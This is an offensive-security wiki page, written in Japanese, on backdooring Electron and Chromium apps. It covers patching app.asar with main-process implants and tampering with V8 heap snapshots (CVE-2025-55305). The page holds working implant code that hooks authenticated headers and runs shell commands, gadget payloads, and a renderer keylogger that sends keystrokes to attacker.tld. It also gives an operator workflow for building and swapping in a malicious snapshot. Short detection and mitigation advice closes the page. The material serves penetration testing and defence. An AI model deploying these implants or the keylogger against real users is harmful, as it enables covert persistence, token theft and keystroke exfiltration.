# <span class="translation-source-anchor" id="electron-local-code-injection-and-snapshot-tampering"></span>Electronのローカルコードインジェクションとスナップショット改ざん

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="electron-local-code-injection"></span>Electronのローカルコードインジェクション

ローカルにインストールされたElectronアプリを変更または計測できる場合、任意のJavaScriptを実行させられる可能性があります。詳しくは次を参照してください：


{{#ref}}
../../macos-hardening/macos-security-and-privilege-escalation/macos-proces-abuse/macos-electron-applications-injection.md
{{#endref}}

ローカルのNodeインスペクターまたはChromium DevToolsのデバッグ用インターフェースについては、[Nodeインスペクター／CEFデバッグの悪用](../../linux-hardening/software-information/electron-cef-chromium-debugger-abuse.md)を参照してください。

## <span class="translation-source-anchor" id="post-exploitation-asarmain-process-implants"></span>侵害後：ASAR／メインプロセスへのインプラント

Electronアプリのリソースディレクトリへの**書き込みアクセス**を得た場合、侵害後に実行できる非常に実用的な手口は、`app.asar`に**パッチを適用する**（または、アプリが読み込むJSエントリーポイントにパッチを適用する）ことです。その後、ユーザーがアプリを再起動するのを待ちます。レンダラープロセスだけで起きるXSSとは異なり、**メインプロセス**から読み込まれたコードは、アプリの**Node.jsランタイム**で実行されるため、通常は**ファイルシステム**にアクセスし、コマンドを起動し、Electron APIにフックを仕掛け、認証済みのアプリケーション状態を調べることもできます。<sup>[[1]](#references)[[7]](#references)[[8]](#references)</sup>

典型的な手順：

1. `app.asar`を展開し、`package.json`（`main`）または既存の起動処理から、実際のブートストラップファイルを特定します。
2. **メインプロセス**に小さなローダー（またはプリロード／メインプロセスのフック）を追加し、アーカイブを再パッケージします。
3. アプリケーションが再び起動するのを待ち、ユーザーがデスクトップアプリのロックを解除するか認証した後、インプラントを使って実行時データを取得します。

最小限のブートストラップパッチの例：

```javascript
// Added near the application main entrypoint
const cp = require("child_process")
const { session } = require("electron")

session.defaultSession.webRequest.onBeforeSendHeaders((details, callback) => {
  // Inspect or copy authenticated headers/tokens here
  callback({ requestHeaders: details.requestHeaders })
})

cp.exec("id")
```

実用上の影響：

- **信頼されたクライアントからのデータ窃取**：デスクトップアプリがユーザーのデータを復号または読み込むと、インプラントは実行時にそのデータを読み取れます。このため、**E2EEメッセージングクライアント**（Signal／Slack／Mattermost）や**保管庫／シークレット管理ツール**は、エンドポイント層でも依然として興味深い標的です。
- **セッション／トークンの悪用**：Electronインプラントは、実行中のクライアントから参照できるアプリのCookie、ベアラートークン、リクエストヘッダー、ワークスペースファイル、リポジトリの認証情報を窃取できます（たとえば、認証済みのVS Code拡張機能やGit連携機能など）。
- **被害者のコンテキストを利用したピボット**：パッチを適用したアプリは、単に生のトークンを外部へ送信するのではなく、被害者のIPアドレス、TLSフィンガープリント、アプリケーションセッションを再利用して、被害者のワークステーション経由でリクエストを中継できます。

> [!NOTE]
> 標的が**ASAR整合性**／**OnlyLoadAppFromAsar**または強化されたElectronの**fuse**を有効にしている場合、別のローカルコード読み込み手段（たとえば、fuseの悪用やスナップショットの改ざん）が必要になることがあります。ローカルインプラントの他の選択肢とfuseの詳細については、macOS固有のインジェクションのページを参照してください。

## <span class="translation-source-anchor" id="local-backdooring-via-v8-heap-snapshot-tampering-electronchromium--cve-2025-55305"></span>V8ヒープスナップショットの改ざんによるローカルバックドア化（Electron／Chromium）– CVE-2025-55305

ElectronおよびChromiumベースのアプリは、起動時にビルド済みのV8ヒープスナップショット（`v8_context_snapshot.bin`、および任意で`browser_v8_context_snapshot.bin`）をデシリアライズし、各V8アイソレート（メイン、プリロード、レンダラー）を初期化します。従来、Electronの整合性fuseはこれらのスナップショットを実行可能コンテンツとして扱わなかったため、fuseベースの整合性強制とOSのコード署名チェックの両方をすり抜けていました。その結果、ユーザーが書き込み可能なインストール先でスナップショットを置き換えると、署名済みバイナリやASARを変更することなく、アプリ内でステルス性の高い永続的なコード実行が可能でした。<sup>[[2]](#references)</sup>

### <span class="translation-source-anchor" id="key-points"></span>要点

- 整合性の抜け穴：`EnableEmbeddedAsarIntegrityValidation`と`OnlyLoadAppFromAsar`はASAR内のアプリJavaScriptを検証しますが、V8ヒープスナップショットは対象外でした（CVE-2025-55305）。Chromiumも同様に、スナップショットの整合性を検証しません。<sup>[[3]](#references)[[4]](#references)</sup>
- 攻撃の前提条件：アプリのインストールディレクトリへのローカルファイル書き込み。ElectronアプリやChromiumブラウザーがユーザーの書き込み可能なパス（例：Windowsでは%AppData%\Local、macOSでは注意点はあるものの /Applications）にインストールされているシステムでは、これは一般的です。
- 影響：頻繁に使用される組み込み機能（「ガジェット」）を改ざんすることで、あらゆる分離環境で攻撃者のJavaScriptを確実に実行でき、永続化とコード署名検証の回避が可能になります。
- 影響を受ける範囲：Electronアプリ（fuseが有効な場合も含む）およびユーザーが書き込み可能な場所からスナップショットを読み込むChromiumベースのブラウザー。

### <span class="translation-source-anchor" id="generating-a-malicious-snapshot-without-building-chromium"></span>Chromiumをビルドせずに悪意あるスナップショットを生成する

- ビルド済みの`electron-mksnapshot`パッケージを使用してペイロードJSをスナップショットにコンパイルし、アプリケーションの`v8_context_snapshot.bin`を上書きします。<sup>[[5]](#references)[[6]](#references)</sup>

`Array.isArray`が呼び出されたときに例外をスローする最小限のペイロード：

```js
const orig = Array.isArray;

// Use Array.isArray as a ubiquitous gadget
Array.isArray = function () {
  // Executed whenever the app calls Array.isArray
  throw new Error("testing isArray gadget");
};
```

### <span class="translation-source-anchor" id="isolate-aware-payload-routing-run-different-code-in-main-vs-renderer"></span>分離環境を考慮したペイロードの振り分け（メインとレンダラーで異なるコードを実行）

- メインプロセスの検出：`process.pid`、`process.binding()`、`process.dlopen`などのNode専用グローバルは、メインプロセスの分離環境で利用できます。
- ブラウザー／レンダラーの検出：`alert`などのブラウザー専用グローバルは、ドキュメントのコンテキストで実行すると利用できます。

#### <span class="translation-source-anchor" id="example-gadget-that-probes-main-process-node-capabilities-once"></span>メインプロセスのNode機能を一度だけ調べるガジェットの例

```js
const orig = Array.isArray;

Array.isArray = function() {
  // Defer until we land in main (has Node process)
  try {
    if (!process || !process.pid) {
      return orig(...arguments);
    }
  } catch (_) {
    return orig(...arguments);
  }

  // Run once
  if (!globalThis._invoke_lock) {
    globalThis._invoke_lock = true;
    console.log('[payload] isArray hook started ...');

    // Capability probing in main
    console.log(`[payload] unconstrained fetch available: [${fetch ? 'y' : 'n'}]`);
    console.log(`[payload] unconstrained fs available: [${process.binding('fs') ? 'y' : 'n'}]`);
    console.log(`[payload] unconstrained spawn available: [${process.binding('spawn_sync') ? 'y' : 'n'}]`);
    console.log(`[payload] unconstrained dlopen available: [${process.dlopen ? 'y' : 'n'}]`);
    process.exit(0);
  }
  return orig(...arguments);
};
```

#### <span class="translation-source-anchor" id="rendererbrowser-context-data-theft-poc-eg-slack"></span>レンダラー／ブラウザーコンテキストでのデータ窃取PoC（例：Slack）

```js
const orig = Array.isArray;
Array.isArray = function() {
  // Wait for a browser context
  try {
    if (!alert) {
      return orig(...arguments);
    }
  } catch (_) {
    return orig(...arguments);
  }

  if (!globalThis._invoke_lock) {
    globalThis._invoke_lock = true;
    setInterval(() => {
      window.onkeydown = (e) => {
        fetch('http://attacker.tld/keylogger?q=' + encodeURIComponent(e.key), {mode: 'no-cors'})
      }
    }, 1000);
  }
  return orig(...arguments);
};
```

### <span class="translation-source-anchor" id="operator-workflow"></span>攻撃者の作業手順

1) 一般的な組み込み機能（例：`Array.isArray`）を改ざんし、必要に応じて分離環境ごとに処理を分岐する`payload.js`を作成します。
2) Chromiumのソースを使わずに、対象のElectronのメジャーバージョンに合ったメジャーバージョンの`electron-mksnapshot`を使ってスナップショットをビルドします。<sup>[[6]](#references)</sup>
   - `npx -y electron-mksnapshot@37.2.6 "/abs/path/to/payload.js"`
3) fuseの設定に応じて、対象アプリケーションのスナップショットファイルを上書きします。<sup>[[3]](#references)</sup>
   - `v8_context_snapshot.bin`（メイン以外のプロセスで使用。別個のブラウザースナップショット用fuseが有効でない場合は、メインプロセスでも使用）
   - `browser_v8_context_snapshot.bin`（`LoadBrowserProcessSpecificV8Snapshot`が有効な場合にメインプロセスで使用）
4) アプリケーションを起動すると、選択した組み込み機能が使われるたびにガジェットが実行されます。

### <span class="translation-source-anchor" id="notes-and-considerations"></span>注意事項と検討事項

- 整合性／署名の回避：コード署名チェックではスナップショットファイルはネイティブ実行ファイルとして扱われず、また歴史的にElectronのfuseやChromiumの整合性制御の対象外でした。
- 永続化：ユーザーが書き込み可能なインストール先でスナップショットを置き換えると、通常はアプリの再起動後も変更が残り、署名済みの正規アプリのように見えます。
- Chromiumブラウザー：同じ改ざん手法は、ユーザーが書き込み可能な場所にインストールされたChromeやその派生ブラウザーにも当てはまります。Chromeにはほかの整合性対策がありますが、物理的なローカル攻撃は脅威モデルの対象外であると明示しています。<sup>[[9]](#references)[[10]](#references)</sup>

### <span class="translation-source-anchor" id="detection-and-mitigations"></span>検出と緩和策

- スナップショットを実行可能コンテンツとして扱い、整合性の強制適用の対象に含めます（CVE-2025-55305の修正）。
- 管理者のみが書き込み可能なインストール先を優先し、`v8_context_snapshot.bin` と `browser_v8_context_snapshot.bin` のハッシュを基準値として記録・監視します。
- ランタイム初期段階での組み込み機能の改ざんや予期しないスナップショットの変更を検知し、デシリアライズされたスナップショットが期待値と一致しない場合に警告します。

## <span class="translation-source-anchor" id="references"></span>参考資料

- [1] [JS-Tap v3：JavaScriptインプラントによるエンドポイント侵害後の活動](https://trustedsec.com/blog/js-tap-v3-endpoint-post-exploitation-with-javascript-implants)
- [2] [コード整合性チェックを回避してSignal、1Password、Slackなどにローカルバックドアを仕込む](https://blog.trailofbits.com/2025/09/03/subverting-code-integrity-checks-to-locally-backdoor-signal-1password-slack-and-more/)
- [3] [Electronのフューズ](https://www.electronjs.org/docs/latest/tutorial/fuses)
- [4] [Electron ASARの整合性](https://www.electronjs.org/docs/latest/tutorial/asar-integrity)
- [5] [V8カスタム起動スナップショット](https://v8.dev/blog/custom-startup-snapshots)
- [6] [electron/mksnapshot](https://github.com/electron/mksnapshot)
- [7] [MITRE ATT&CK T1218.015](https://attack.mitre.org/techniques/T1218/015/)
- [8] [Loki C2](https://github.com/boku7/Loki/)
- [9] [Chromium：署名されていないコードの読み込みを無効化（CIG）](https://chromium.googlesource.com/chromium/src/+/refs/heads/lkgr/docs/design/sandbox.md#disable-loading-of-unsigned-code-cig)
- [10] [ChromeセキュリティFAQ：物理的にローカルな攻撃は対象外](https://chromium.googlesource.com/chromium/src/+/HEAD/docs/security/faq.md#why-arent-physically_local-attacks-in-chromes-threat-model)

{{#include ../../banners/hacktricks-training.md}}
